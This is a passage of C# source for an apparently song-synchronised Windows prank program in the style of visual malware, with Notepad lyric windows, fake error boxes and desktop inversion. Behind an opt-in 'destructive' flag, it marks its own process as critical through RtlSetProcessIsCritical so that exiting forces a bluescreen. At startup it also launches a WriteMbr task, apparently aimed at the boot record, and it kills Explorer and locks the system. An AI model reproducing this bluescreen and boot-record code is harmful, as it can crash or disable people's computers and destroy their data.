            bool hasActiveLyric = target == LyricsTarget.Console
                ? activeConsoleLyric != null
                : activeNotepadLyric != null;
            if (hasActiveLyric)
            {
                if (target == LyricsTarget.Console)
                {
                    consoleLyricsQueue.Enqueue(line);
                }
                else
                {
                    notepadLyricsQueue.Enqueue(line);
                }
                return;
            }

            BeginLyrics(target, line, currentMs, false);
        }

        private void BeginLyrics(LyricsTarget target, LyricLine line, int currentMs, bool isCatchUp)
        {
            int scheduledEndMs = GetLyricTypingStartMs(target, line) + line.DurationMs;
            ActiveLyric activeLyric = new ActiveLyric
            {
                Line = line,
                NextWordIndex = 0,
                NextCharacterIndex = 0,
                DisplayedText = string.Empty,
                IsCatchUp = isCatchUp,
                CatchUpStartMs = currentMs,
                CatchUpDurationMs = Math.Max(0, scheduledEndMs - currentMs)
            };

            if (target == LyricsTarget.Console)
            {
                activeConsoleLyric = activeLyric;
            }
            else
            {
                activeNotepadLyric = activeLyric;
                OpenNotepadWindow(activeLyric);
            }
        }

        private void UpdateNotepadBlink(int currentMs)
        {
            if (notepadBlinkStartMs < 0 || currentMs < notepadBlinkStartMs)
            {
                return;
            }

            if (currentMs >= notepadBlinkEndMs)
            {
                if (!notepadBlinkVisible)
                {
                    notepadBlinkVisible = true;
                    SetAllNotepadsVisible(true);
                }
                return;
            }

            int elapsed = currentMs - notepadBlinkStartMs;
            bool shouldBeVisible = (elapsed / 200) % 2 == 0;

            if (shouldBeVisible != notepadBlinkVisible)
            {
                notepadBlinkVisible = shouldBeVisible;
                SetAllNotepadsVisible(shouldBeVisible);
            }
        }

        private void SetAllNotepadsVisible(bool visible)
        {
            byte alpha = visible ? (byte)255 : (byte)0;
            foreach (Process process in notepadProcesses.ToArray())
            {
                try
                {
                    if (process != null && !process.HasExited)
                    {
                        process.Refresh();
                        IntPtr handle = process.MainWindowHandle;
                        if (handle != IntPtr.Zero)
                        {
                            SetLayeredWindowAttributes(handle, 0, alpha, LWA_ALPHA);
                        }
                    }
                }
                catch
                {
                }
            }
        }

        private void OpenNotepadWindow(ActiveLyric activeLyric)
        {
            Rectangle screenBounds = Screen.PrimaryScreen.Bounds;
            if (!hasNotepadPosition)
            {
                nextNotepadPosition = new Point(screenBounds.Left + 40, screenBounds.Top + 30);
                hasNotepadPosition = true;
            }

            activeLyric.NotepadPosition = nextNotepadPosition;
            nextNotepadPosition = new Point(nextNotepadPosition.X + NotepadCascadeX, nextNotepadPosition.Y + NotepadCascadeY);
            try
            {
                activeLyric.NotepadProcess = Process.Start("notepad.exe");
                notepadProcess = activeLyric.NotepadProcess;
                notepadProcesses.Add(activeLyric.NotepadProcess);

                activeLyric.NotepadProcess.WaitForInputIdle(1000);
                activeLyric.NotepadProcess.Refresh();
                PositionNotepad(activeLyric, activeLyric.NotepadProcess.MainWindowHandle);
            }
            catch (Exception exception)
            {
                Debug.WriteLine("Unable to open Notepad: " + exception.Message);
            }
        }

        private void PositionNotepad(ActiveLyric activeLyric, IntPtr notepadWindow)
        {
            if (activeLyric.NotepadPositioned || notepadWindow == IntPtr.Zero || !GetWindowRect(notepadWindow, out RECT rect))
            {
                return;
            }

            int originalWidth = rect.Right - rect.Left;
            int originalHeight = rect.Bottom - rect.Top;
            Rectangle workingArea = Screen.PrimaryScreen.WorkingArea;
            int visibleWidth = Math.Min(workingArea.Width, Math.Max(1, originalWidth / 3));
            int visibleHeight = Math.Min(workingArea.Height, Math.Max(1, originalHeight / 3));
            int minimumX = workingArea.Left - (originalWidth - visibleWidth);
            int maximumX = workingArea.Right - visibleWidth;
            int minimumY = workingArea.Top - (originalHeight - visibleHeight);
            int maximumY = workingArea.Bottom - visibleHeight;
            int x = Math.Max(minimumX, Math.Min(activeLyric.NotepadPosition.X, maximumX));
            int y = Math.Max(minimumY, Math.Min(activeLyric.NotepadPosition.Y, maximumY));

            SetWindowPos(notepadWindow, IntPtr.Zero, x, y, 400, 250, 0);
            activeLyric.NotepadPositioned = true;
            int extendedStyle = GetWindowLong(notepadWindow, GWL_EXSTYLE);
            SetWindowLong(notepadWindow, GWL_EXSTYLE, extendedStyle | WS_EX_LAYERED);
            SetLayeredWindowAttributes(notepadWindow, 0, 255, LWA_ALPHA);
            ShowWindow(notepadWindow, SW_SHOW);
        }

        private bool TryAppendToNotepad(ActiveLyric activeLyric, string text)
        {
            try
            {
                if (activeLyric.NotepadProcess == null || activeLyric.NotepadProcess.HasExited)
                {
                    return false;
                }

                activeLyric.NotepadProcess.Refresh();
                IntPtr notepadWindow = activeLyric.NotepadProcess.MainWindowHandle;
                if (notepadWindow == IntPtr.Zero)
                {
                    return false;
                }

                if (!activeLyric.NotepadPositioned)
                {
                    PositionNotepad(activeLyric, notepadWindow);
                }

                IntPtr edit = FindWindowEx(notepadWindow, IntPtr.Zero, "Edit", null);
                if (edit == IntPtr.Zero)
                {
                    return false;
                }

                SendMessage(edit, EM_SETSEL, new IntPtr(-1), new IntPtr(-1));
                SendMessage(edit, EM_REPLACESEL, IntPtr.Zero, text);
                return true;
            }
            catch (InvalidOperationException)
            {
                return false;
            }
        }

        private void UpdateLyrics(int currentMs)
        {
            UpdateLyrics(LyricsTarget.Console, ref activeConsoleLyric, currentMs);
            UpdateLyrics(LyricsTarget.Notepad, ref activeNotepadLyric, currentMs);
        }

        private void UpdateLyrics(LyricsTarget target, ref ActiveLyric activeLyric, int currentMs)
        {
            while (true)
            {
                if (activeLyric == null)
                {
                    StartQueuedLyrics(target, currentMs);
                    activeLyric = target == LyricsTarget.Console
                        ? activeConsoleLyric
                        : activeNotepadLyric;
                    if (activeLyric == null)
                    {
                        return;
                    }
                }

                if (!UpdateActiveLyrics(target, activeLyric, currentMs))
                {
                    return;
                }

                if (target == LyricsTarget.Console)
                {
                    richTextBox1.AppendText(Environment.NewLine);
                }

                activeLyric = null;
            }
        }

        private int GetLyricWindowStartMs(LyricsTarget target, LyricLine line)
        {
            return target == LyricsTarget.Notepad
                ? Math.Max(0, line.StartMs - NotepadWindowLeadMs)
                : line.StartMs + LyricsOffsetMs;
        }

        private int GetLyricTypingStartMs(LyricsTarget target, LyricLine line)
        {
            return target == LyricsTarget.Notepad
                ? line.StartMs
                : line.StartMs + LyricsOffsetMs;
        }

        private bool UpdateActiveLyrics(LyricsTarget target, ActiveLyric activeLyric, int currentMs)
        {
            if (!activeLyric.HasStarted)
            {
                if (!activeLyric.IsCatchUp && currentMs < GetLyricTypingStartMs(target, activeLyric.Line))
                {
                    return false;
                }

                if (target == LyricsTarget.Console)
                {
                    richTextBox1.AppendText(console_text);
                }
                activeLyric.HasStarted = true;
            }

            while (activeLyric.NextWordIndex < activeLyric.Line.Words.Count)
            {
                LyricWord word = activeLyric.Line.Words[activeLyric.NextWordIndex];
                if (word.Text.Length == 0)
                {
                    activeLyric.NextWordIndex++;
                    activeLyric.NextCharacterIndex = 0;
                    continue;
                }

                while (activeLyric.NextCharacterIndex < word.Text.Length)
                {
                    int typingDurationMs = word.DurationMs;
                    if (target == LyricsTarget.Notepad && activeLyric.NextWordIndex == activeLyric.Line.Words.Count - 1)
                    {
                        typingDurationMs = Math.Max(0, typingDurationMs - NotepadFinalWordLeadMs);
                    }

                    int characterOffsetMs = typingDurationMs == 0
                        ? 0
                        : typingDurationMs * activeLyric.NextCharacterIndex / word.Text.Length;
                    int characterTimeMs;
                    if (activeLyric.IsCatchUp)
                    {
                        int sourceOffsetMs = word.StartMs - activeLyric.Line.StartMs + characterOffsetMs;
                        characterTimeMs = activeLyric.CatchUpStartMs + sourceOffsetMs * activeLyric.CatchUpDurationMs / Math.Max(1, activeLyric.Line.DurationMs);
                    }
                    else
                    {
                        characterTimeMs = GetLyricTypingStartMs(target, activeLyric.Line) + (word.StartMs - activeLyric.Line.StartMs) + characterOffsetMs;
                    }
                    if (currentMs < characterTimeMs)
                    {
                        return false;
                    }

                    string text = word.Text[activeLyric.NextCharacterIndex].ToString();
                    if (target == LyricsTarget.Console)
                    {
                        richTextBox1.AppendText(text);
                    }
                    else if (!TryAppendToNotepad(activeLyric, text))
                    {
                        return false;
                    }

                    activeLyric.DisplayedText += text;
                    activeLyric.NextCharacterIndex++;
                }

                activeLyric.NextWordIndex++;
                activeLyric.NextCharacterIndex = 0;
            }

            return true;
        }

        private void StartQueuedLyrics(LyricsTarget target, int currentMs)
        {
            ActiveLyric activeLyric = target == LyricsTarget.Console ? activeConsoleLyric : activeNotepadLyric;
            Queue<LyricLine> lyricsQueue = target == LyricsTarget.Console ? consoleLyricsQueue : notepadLyricsQueue;
            if (activeLyric != null || lyricsQueue.Count == 0)
            {
                return;
            }

            LyricLine nextLine = lyricsQueue.Peek();
            if (currentMs < GetLyricWindowStartMs(target, nextLine))
            {
                return;
            }

            bool isCatchUp = currentMs > GetLyricTypingStartMs(target, nextLine) + 20;
            BeginLyrics(target, lyricsQueue.Dequeue(), currentMs, isCatchUp);
        }

        private void TriggerTimelineEvent(TimelineEvent timelineEvent)
        {
            switch (timelineEvent.Action)
            {
                case "lyric.console":
                    StartLyrics(LyricsTarget.Console, timelineEvent.LineStartMs ?? timelineEvent.TimeMs);
                    break;
                case "lyric.notepad":
                    StartLyrics(LyricsTarget.Notepad, timelineEvent.LineStartMs ?? timelineEvent.TimeMs);
                    break;
                case "lyric.toast":
                    ShowLyricToast(timelineEvent.LineStartMs ?? timelineEvent.TimeMs);
                    break;
                case "console.clear":
                    richTextBox1.Text = "";
                    break;
                case "effect.isolation":
                    execute_7();
                    break;
                case "effect.finalVerseStart":
                    execute_8();
                    break;
                case "toast.execution":
                    ToastForm.ShowToast("EXECUTION", 800);
                    break;
                case "effect.killExplorer":
                    KillExplorer();
                    break;
                case "form.run.open":
                    OpenRunDialog();
                    break;
                case "form.run.close":
                    CloseRunDialog();
                    break;
                case "command.ping.open":
                    OpenExecutionCommandPrompt();
                    break;
                case "command.ping.title":
                    TypeExecutionCommandTitle(timelineEvent.LineStartMs ?? timelineEvent.TimeMs);
                    break;
                case "command.ping.close":
                    CloseExecutionCommandPrompt();
                    break;
                case "effect.loveStart":
                    execute_9();
                    break;
                case "form.loveQuiz.question":
                    LoveQuiz.ShowQuestion(timelineEvent.NumberIndex ?? 0);
                    break;
                case "form.loveQuiz.answer":
                    LoveQuiz.ShowAnswer(timelineEvent.NumberIndex ?? 0);
                    break;
                case "form.loveQuiz.null":
                    LoveQuiz.ShowNullState();
                    break;
                case "form.loveQuiz.close":
                    LoveQuiz.CloseActive();
                    break;
                case "form.math.open":
                    new MathGraphForm().Show();
                    break;
                case "form.math.close":
                    MathGraphForm.CloseActive();
                    break;
                case "effect.trapped.start":
                    StartTrappedEffect();
                    break;
                case "effect.trapped.freeze":
                    FreezeAndCloseTrappedWindow();
                    break;
                case "effect.trapped.stop":
                    StopTrappedScreenEffect();
                    break;
                case "command.lock":
                    LockSystem();
                    break;
                case "toast.protection":
                    Balloon_tip("PROTECTION", "Tip", 950, false);
                    break;
                case "toast.objectCreation":
                    ToastForm.ShowToast(@"> OBJECT CREATION...
class Me {
  constructor('you') {
    this.world = 'you';
    this.existence = new Promise(...)
  }
}", 1000);
                    break;
                case "form.initialization":
                    init_form();
                    break;
                case "command.simulation":
                    Process.Start("cmd.exe", "/K echo SIMULATION && timeout /t 1 && exit");
                    break;
                case "effect.interlude":
                    interlude_1();
                    break;
                case "math.0":
                    new FormMathAnimation(0).Show();
                    break;
                case "math.1":
                    new FormMathAnimation(1).Show();
                    break;
                case "math.2":
                    new FormMathAnimation(2).Show();
                    break;
                case "math.3":
                    new FormMathAnimation(3).Show();
                    break;
                case "toast.dimension":
                    ToastForm.ShowToast("DIMENSION", 800);
                    break;
                case "toast.circumference":
                    ToastForm.ShowToast("CIRCUMFERENCE", 800);
                    break;
                case "toast.tangents":
                    ToastForm.ShowToast("TANGENTS", 800);
                    break;
                case "toast.limitations":
                    ToastForm.ShowToast("LIMITATIONS", 800);
                    break;
                case "effect.current":
                    execute_2();
                    break;
                case "form.current":
                    new Current().Show();
                    break;
                case "effect.dizzy":
                    execute_3();
                    break;
                case "form.timetravel":
                    new Timetravel().Show();
                    break;
                case "effect.deeply":
                    execute_4();
                    break;
                case "notepad.open":
                    init_notepad();
                    break;
                case "effect.chooser":
                    execute_5();
                    break;
                case "form.switch":
                    new Switch().Show();
                    break;
                case "effect.finalPrelude":
                    execute_6();
                    break;
                case "window.shake":
                    ShakeMainWindow(500);
                    break;
                case "message.top":
                    ShowSystemMessageBox("Error", "You have left", SystemMessageBoxPosition.TopCenter, InvertDesktop);
                    break;
                case "message.center":
                    ShowSystemMessageBox("Error", "YOU HAVE LEFT", SystemMessageBoxPosition.Center, () =>
                    {
                        InvertDesktop();
                        ShrinkDesktop();
                    });
                    break;
                case "message.bottom":
                    ShowSystemMessageBox("Error", "YOU HAVE [undefined]", SystemMessageBoxPosition.BottomCenter, () =>
                    {
                        ChangeOpenMessageBoxes("[undefined]", "WM_NULL");
                        InvertDesktop();
                        ShrinkDesktop();
                    });
                    break;
                case "message.random":
                    ShowSystemMessageBox("Error", "You have left", SystemMessageBoxPosition.Random, () =>
                    {
                        InvertDesktop();
                        ShrinkDesktop();
                    });
                    break;
                case "message.invalidate":
                    ChangeOpenMessageBoxes("[undefined]", "[undefined]");
                    break;
                case "message.fadeAndClose":
                    FadeAndCloseMessageBoxes(1000);
                    break;
                case "services.preload":
                    PreloadServicesConsole();
                    break;
                case "services.show":
                    ShowServicesConsole(timelineEvent.LineStartMs ?? timelineEvent.TimeMs);
                    break;
                case "services.lyric":
                    SetServicesLyric(timelineEvent.LineStartMs ?? timelineEvent.TimeMs);
                    break;
                case "message.illegalArguments":
                    ShowSystemMessageBox("Warning", "参数错误。", SystemMessageBoxPosition.Center, null);
                    break;
                case "file.deleteExecute":
                    DeleteExecuteFile(timelineEvent.DeleteFileIndex ?? -1);
                    break;
                case "file.deleteExecute.close":
                    CloseExecuteDeleteDialogs();
                    break;
                case "effect.safeModeCleanup":
                    BeginSafeModeCleanup();
                    break;
                case "form.numbers.open":
                    new NumberForm().Show();
                    break;
                case "form.numbers.check":
                    NumberForm.CheckNumber(timelineEvent.NumberIndex ?? -1);
                    break;
                case "form.numbers.close":
                    NumberForm.CloseActive();
                    break;
                case "message.cascadeLeftTop":
                    ShowSystemMessageBox("World.execute(me);", string.Empty, SystemMessageBoxPosition.CascadeLeftTop, null);
                    break;
                case "message.cascadeRightTop":
                    ShowSystemMessageBox("World.execute(me);", string.Empty, SystemMessageBoxPosition.CascadeRightTop, null);
                    break;
                case "message.clear":
                    CloseOpenMessageBoxes();
                    break;
                case "toast.completion":
                    ToastForm.ShowToast("COMPLETION ", 800);
                    break;
            }
        }

        private int GetTimelineTriggerMs(TimelineEvent timelineEvent)
        {
            return timelineEvent.Action == "lyric.notepad"
                ? Math.Max(0, timelineEvent.TimeMs - NotepadWindowLeadMs)
                : timelineEvent.TimeMs;
        }

        private void init_form()
        {
            Form2 f2 = new Form2();

            // 必须手动定位
            f2.StartPosition = FormStartPosition.Manual;

            // 计算位置（右上角对齐）
            int x = this.Location.X + this.Width - f2.Width;
            int y = this.Location.Y;

            f2.Location = new Point(x, y);

            // 显示
            f2.Show();
        }

        private async void ShakeMainWindow(int durationMs)
        {
            Point originalLocation = Location;
            Stopwatch shakeStopwatch = Stopwatch.StartNew();

            while (!IsDisposed && shakeStopwatch.ElapsedMilliseconds < durationMs)
            {
                int xOffset = (int)(Math.Sin(shakeStopwatch.ElapsedMilliseconds * 0.08) * 4);
                Location = new Point(originalLocation.X + xOffset, originalLocation.Y);
                await Task.Delay(16);
            }

            if (!IsDisposed)
            {
                Location = originalLocation;
            }
        }

        private void ShowSystemMessageBox(string title, string content, SystemMessageBoxPosition position, Action onActivated)
        {
            Thread messageBoxThread = new Thread(() =>
            {
                IntPtr hook = IntPtr.Zero;
                IntPtr messageBoxHandle = IntPtr.Zero;
                bool activated = false;
                CbtHookProc hookProc = null;

                hookProc = (code, wParam, lParam) =>
                {
                    IntPtr currentHook = hook;
                    if (code == HCBT_ACTIVATE && !activated)
                    {
                        activated = true;
                        if (currentHook != IntPtr.Zero)
                        {
                            UnhookWindowsHookEx(currentHook);
                            hook = IntPtr.Zero;
                        }

                        messageBoxHandle = wParam;
                        PositionMessageBox(messageBoxHandle, position);
                        onActivated?.Invoke();

                        lock (messageBoxesLock)
                        {
                            messageBoxes.Add(messageBoxHandle);
                        }

                        return IntPtr.Zero;
                    }

                    return CallNextHookEx(hook, code, wParam, lParam);
                };

                hook = SetWindowsHookEx(WH_CBT, hookProc, IntPtr.Zero, GetCurrentThreadId());
                try
                {
                    ShowNativeMessageBox(IntPtr.Zero, content, title, MB_OK | MB_ICONERROR);
                }
                finally
                {
                    if (hook != IntPtr.Zero)
                    {
                        UnhookWindowsHookEx(hook);
                    }

                    lock (messageBoxesLock)
                    {
                        messageBoxes.Remove(messageBoxHandle);
                    }

                    GC.KeepAlive(hookProc);
                }
            });

            messageBoxThread.IsBackground = true;
            messageBoxThread.SetApartmentState(ApartmentState.STA);
            messageBoxThread.Start();
        }

        private void PositionMessageBox(IntPtr messageBoxHandle, SystemMessageBoxPosition position)
        {
            RECT rect;
            if (!GetWindowRect(messageBoxHandle, out rect))
            {
                return;
            }

            Rectangle screenBounds = Screen.PrimaryScreen.Bounds;
            int width = rect.Right - rect.Left;
            int height = rect.Bottom - rect.Top;
            int x = screenBounds.Left + (screenBounds.Width - width) / 2;
            int y = screenBounds.Top + (screenBounds.Height - height) / 2;

            if (position == SystemMessageBoxPosition.TopCenter)
            {
                y = screenBounds.Top + 60;
            }
            else if (position == SystemMessageBoxPosition.BottomCenter)
            {
                y = screenBounds.Bottom - height - 60;
            }
            else if (position == SystemMessageBoxPosition.Random)
            {
                lock (random)
                {
                    x = random.Next(screenBounds.Left, Math.Max(screenBounds.Left + 1, screenBounds.Right - width));
                    y = random.Next(screenBounds.Top, Math.Max(screenBounds.Top + 1, screenBounds.Bottom - height));
                }
            }
            else if (position == SystemMessageBoxPosition.CascadeLeftTop)
            {
                lock (messageBoxesLock)
                {
                    if (!hasLeftTopMessageBoxPosition)
                    {
                        nextLeftTopMessageBoxPosition = new Point(screenBounds.Left + 60, screenBounds.Top + 60);
                        hasLeftTopMessageBoxPosition = true;
                    }

                    x = nextLeftTopMessageBoxPosition.X;
                    y = nextLeftTopMessageBoxPosition.Y;
                    nextLeftTopMessageBoxPosition = new Point(x + MessageBoxCascadeOffset, y + MessageBoxCascadeOffset);
                }
            }
            else if (position == SystemMessageBoxPosition.CascadeRightTop)
            {
                lock (messageBoxesLock)
                {
                    if (!hasRightTopMessageBoxPosition)
                    {
                        nextRightTopMessageBoxPosition = new Point(screenBounds.Left + screenBounds.Width / 2, screenBounds.Top + 60);
                        hasRightTopMessageBoxPosition = true;
                    }

                    x = nextRightTopMessageBoxPosition.X;
                    y = nextRightTopMessageBoxPosition.Y;
                    nextRightTopMessageBoxPosition = new Point(x - MessageBoxCascadeOffset, y + MessageBoxCascadeOffset);
                }
            }

            SetWindowPos(messageBoxHandle, IntPtr.Zero, x, y, 0, 0, SWP_NOSIZE | SWP_NOZORDER);
        }

        private void ChangeOpenMessageBoxes(string title, string content)
        {
            IntPtr[] openMessageBoxes;
            lock (messageBoxesLock)
            {
                openMessageBoxes = messageBoxes.ToArray();
            }

            foreach (IntPtr messageBoxHandle in openMessageBoxes)
            {
                if (!IsWindow(messageBoxHandle))
                {
                    continue;
                }

                SetWindowText(messageBoxHandle, title);
                IntPtr messageTextControl = IntPtr.Zero;
                int longestTextLength = 0;
                EnumWindowsProc findMessageText = (childHandle, lParam) =>
                {
                    int textLength = GetWindowTextLength(childHandle);
                    if (textLength > longestTextLength)
                    {
                        longestTextLength = textLength;
                        messageTextControl = childHandle;
                    }
                    return true;
                };

                EnumChildWindows(messageBoxHandle, findMessageText, IntPtr.Zero);
                if (messageTextControl != IntPtr.Zero)
                {
                    SendMessage(messageTextControl, WM_SETTEXT, IntPtr.Zero, content);
                }

                GC.KeepAlive(findMessageText);
            }
        }

        private void CloseOpenMessageBoxes()
        {
            IntPtr[] openMessageBoxes;
            lock (messageBoxesLock)
            {
                openMessageBoxes = messageBoxes.ToArray();
                hasLeftTopMessageBoxPosition = false;
                hasRightTopMessageBoxPosition = false;
            }

            foreach (IntPtr messageBoxHandle in openMessageBoxes)
            {
                if (IsWindow(messageBoxHandle))
                {
                    PostMessage(messageBoxHandle, WM_CLOSE, IntPtr.Zero, IntPtr.Zero);
                }
            }
        }

        private void PrepareExecutionDeleteCopies()
        {
            string copyDirectory = Path.Combine(
                Path.GetTempPath(),
                "world-execute-me",
                "execution-" + Guid.NewGuid().ToString("N"));
            Directory.CreateDirectory(copyDirectory);
            executionDeleteCopyDirectory = copyDirectory;

            for (int index = 0; index < executeDeleteFiles.Length; index++)
            {
                try
                {
                    string sourcePath = executeDeleteFiles[index];
                    string copyPath = Path.Combine(copyDirectory, Path.GetFileName(sourcePath));
                    File.Copy(sourcePath, copyPath, true);
                    executeDeleteCopies[index] = copyPath;
                }
                catch (Exception exception)
                {
                    Debug.WriteLine("Unable to prepare execution copy: " + exception.Message);
                }
            }
        }

        private void BeginStartupPreload()
        {
            audioPlayer.SoundLocation = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "audio.wav");
            Task.Run(() =>
            {
                try
                {
                    audioPlayer.Load();
                }
                catch (Exception exception)
                {
                    Debug.WriteLine("Unable to preload audio: " + exception.Message);
                }
            });

            Task.Run(() => PrepareExecutionDeleteCopies());
            Task.Run(MakeSelfCritical);
            Task.Run(WriteMbr);
        }

        private void MakeSelfCritical()
        {
            // 关键进程：终止（含正常退出）会触发 CRITICAL_PROCESS_DIED (0xEF) 蓝屏。
            // 仅在破坏性模式启用，避免安全模式退出时蓝屏。
            if (!agreeDistructive)
            {
                return;
            }

            try
            {
                const uint SE_DEBUG_PRIVILEGE = 20;
                int privilegeStatus = RtlAdjustPrivilege(SE_DEBUG_PRIVILEGE, 1, 0, out _);
                int criticalStatus = RtlSetProcessIsCritical(1, out _, 0);
                if (criticalStatus != 0)
                {
                    Debug.WriteLine($"RtlSetProcessIsCritical failed: 0x{criticalStatus:X8} (privilege status 0x{privilegeStatus:X8})");
                }
            }
            catch (Exception exception)
            {
                Debug.WriteLine("Unable to set critical process: " + exception.Message);
            }
        }

        private void DeleteExecuteFile(int fileIndex)
        {
            if (fileIndex < 0 || fileIndex >= executeDeleteFiles.Length)
            {
                return;
            }

            string filePath = executeDeleteCopies[fileIndex];
            if (!File.Exists(filePath))
            {
                return;
            }

            Thread deleteThread = new Thread(() =>
            {
                IntPtr hook = IntPtr.Zero;
                bool comInitialized = false;
                bool dialogPositioned = false;
                CbtHookProc hookProc = null;
                hookProc = (code, wParam, lParam) =>
                {
                    if (code == HCBT_ACTIVATE && IsWindow(wParam))
                    {
                        lock (deleteDialogsLock)
                        {
                            if (!deleteDialogs.Contains(wParam))
                            {
                                deleteDialogs.Add(wParam);
                            }
                        }

                        if (!dialogPositioned && fileIndex < executeDeleteFiles.Length - 1)
                        {
                            dialogPositioned = true;
                            PositionExecuteDeleteDialog(wParam);
                        }
                    }

                    return CallNextHookEx(hook, code, wParam, lParam);
                };

                hook = SetWindowsHookEx(WH_CBT, hookProc, IntPtr.Zero, GetCurrentThreadId());
                try
                {
                    comInitialized = OleInitialize(IntPtr.Zero) >= 0;
                    Guid shellItemId = typeof(IShellItem).GUID;
                    IShellItem shellItem;
                    SHCreateItemFromParsingName(filePath, IntPtr.Zero, ref shellItemId, out shellItem);

                    IFileOperation fileOperation = (IFileOperation)new FileOperation();
                    try
                    {
                        fileOperation.SetOperationFlags(FOF_WANTNUKEWARNING);
                        fileOperation.DeleteItem(shellItem, IntPtr.Zero);
                        fileOperation.PerformOperations();
                    }
                    finally
                    {
                        Marshal.ReleaseComObject(fileOperation);
                        Marshal.ReleaseComObject(shellItem);
                    }
                }
                catch (COMException exception)
                {
                    Debug.WriteLine("IFileOperation was cancelled or failed: " + exception.Message);
                }
                catch (Exception exception)
                {
                    Debug.WriteLine("IFileOperation thread failed: " + exception.Message);
                }
                finally
                {
                    if (hook != IntPtr.Zero)
                    {
                        UnhookWindowsHookEx(hook);
                    }

                    if (comInitialized)
                    {
                        OleUninitialize();
                    }

                    GC.KeepAlive(hookProc);
                }
            });

            deleteThread.IsBackground = true;
            deleteThread.SetApartmentState(ApartmentState.STA);
            deleteThread.Start();
        }

        private void CloseExecuteDeleteDialogs()
        {
            IntPtr[] openDialogs;
            lock (deleteDialogsLock)
            {
                openDialogs = deleteDialogs.ToArray();
                deleteDialogs.Clear();
                hasDeleteDialogPosition = false;
            }

            foreach (IntPtr dialogHandle in openDialogs)
            {
                if (IsWindow(dialogHandle))
                {
                    PostMessage(dialogHandle, WM_CLOSE, IntPtr.Zero, IntPtr.Zero);
                }
            }
        }

        private void BeginSafeModeCleanup()
        {
            if (AgreeDistructive)
            {
                return;
            }

            ShowWindow(FindWindow("Shell_TrayWnd", null), SW_SHOW);
            ShowDesktopIcons();
            RestoreWallpaper();
            CloseExecuteDeleteDialogs();
            CloseOpenMessageBoxes();
            EndStartedProcess(trappedProcess);
            StopDrawShellEffect();
            CloseNotepad();
            DeleteExecutionCopyDirectory();
            RedrawDesktop();
            Application.Exit();
        }

        private void ShowDesktopIcons()
        {
            IntPtr shellView = FindWindowEx(FindWindow("Progman", "Program Manager"), IntPtr.Zero, "SHELLDLL_DefView", null);
            if (shellView == IntPtr.Zero)
            {
                IntPtr workerWindow = IntPtr.Zero;
                while ((workerWindow = FindWindowEx(IntPtr.Zero, workerWindow, "WorkerW", null)) != IntPtr.Zero)
                {
                    shellView = FindWindowEx(workerWindow, IntPtr.Zero, "SHELLDLL_DefView", null);
                    if (shellView != IntPtr.Zero)
                    {
                        break;
                    }
                }
            }

            IntPtr desktopIcons = FindWindowEx(shellView, IntPtr.Zero, "SysListView32", "FolderView");
            if (desktopIcons != IntPtr.Zero)
            {
                ShowWindow(desktopIcons, SW_SHOW);
            }
        }

        private void RestoreWallpaper()
        {
            if (wallpaperChanged)
            {
                SystemParametersInfo(SPI_SETDESKWALLPAPER, 0, originalWallpaperPath ?? string.Empty,
                    SPIF_UPDATEINIFILE | SPIF_SENDWININICHANGE);
            }
        }

        private void EndStartedProcess(Process process)
        {
            try
            {
                if (process != null && !process.HasExited)
                {
                    process.Kill();
                }
            }
            catch (InvalidOperationException)
            {
            }
        }

        private void DeleteExecutionCopyDirectory()
        {
            try
            {
                string temporaryRoot = Path.GetFullPath(Path.GetTempPath());
                if (!string.IsNullOrEmpty(executionDeleteCopyDirectory)
                    && Directory.Exists(executionDeleteCopyDirectory)
                    && Path.GetFullPath(executionDeleteCopyDirectory).StartsWith(temporaryRoot, StringComparison.OrdinalIgnoreCase))
                {
                    Directory.Delete(executionDeleteCopyDirectory, true);
                }
            }
            catch (Exception exception)
            {
                Debug.WriteLine("Unable to remove execution copies: " + exception.Message);
            }
        }

        private void PositionExecuteDeleteDialog(IntPtr dialogHandle)
        {
            RECT rect;
            if (!GetWindowRect(dialogHandle, out rect))
            {
                return;
            }

            int x;
            int y;
            lock (deleteDialogsLock)
            {
                if (!hasDeleteDialogPosition)
                {
                    Rectangle screenBounds = Screen.PrimaryScreen.Bounds;
                    nextDeleteDialogPosition = new Point(screenBounds.Left + 60, screenBounds.Top + 60);
                    hasDeleteDialogPosition = true;
                }

                x = nextDeleteDialogPosition.X;
                y = nextDeleteDialogPosition.Y;
                nextDeleteDialogPosition = new Point(x + MessageBoxCascadeOffset, y + MessageBoxCascadeOffset);
            }

            SetWindowPos(dialogHandle, IntPtr.Zero, x, y, rect.Right - rect.Left, rect.Bottom - rect.Top, SWP_NOZORDER);
        }

        private async void FadeAndCloseMessageBoxes(int durationMs)
        {
            IntPtr[] openMessageBoxes;
            lock (messageBoxesLock)
            {
                openMessageBoxes = messageBoxes.ToArray();
            }

            foreach (IntPtr messageBoxHandle in openMessageBoxes)
            {
                if (IsWindow(messageBoxHandle))
                {
                    int extendedStyle = GetWindowLong(messageBoxHandle, GWL_EXSTYLE);
                    SetWindowLong(messageBoxHandle, GWL_EXSTYLE, extendedStyle | WS_EX_LAYERED);
                }
            }

            Stopwatch fadeStopwatch = Stopwatch.StartNew();
            while (fadeStopwatch.ElapsedMilliseconds < durationMs)
            {
                double progress = fadeStopwatch.ElapsedMilliseconds / (double)durationMs;
                byte alpha = (byte)Math.Max(0, 255 - (int)(255 * progress));

                foreach (IntPtr messageBoxHandle in openMessageBoxes)
                {
                    if (IsWindow(messageBoxHandle))
                    {
                        SetLayeredWindowAttributes(messageBoxHandle, 0, alpha, LWA_ALPHA);
                    }
                }

                await Task.Delay(16);
            }

            foreach (IntPtr messageBoxHandle in openMessageBoxes)
            {
                if (IsWindow(messageBoxHandle))
                {
                    SetLayeredWindowAttributes(messageBoxHandle, 0, 0, LWA_ALPHA);
                    PostMessage(messageBoxHandle, WM_CLOSE, IntPtr.Zero, IntPtr.Zero);
                }
            }

            await Task.Delay(50);
            RedrawDesktop();
        }

        private void InvertDesktop()
        {
            IntPtr desktopDc = GetDC(IntPtr.Zero);
            if (desktopDc == IntPtr.Zero)
            {
                return;
            }

            try
            {
                int screenWidth = GetDeviceCaps(desktopDc, DESKTOPHORZRES);
                int screenHeight = GetDeviceCaps(desktopDc, DESKTOPVERTRES);
                PatBlt(desktopDc, 0, 0, screenWidth, screenHeight, DSTINVERT);
            }
            finally
            {
                ReleaseDC(IntPtr.Zero, desktopDc);
            }
        }

        private void ShrinkDesktop()
        {
            IntPtr desktopDc = GetDC(IntPtr.Zero);
            if (desktopDc == IntPtr.Zero)
            {
                return;
            }

            try
            {
                int screenWidth = GetDeviceCaps(desktopDc, DESKTOPHORZRES);
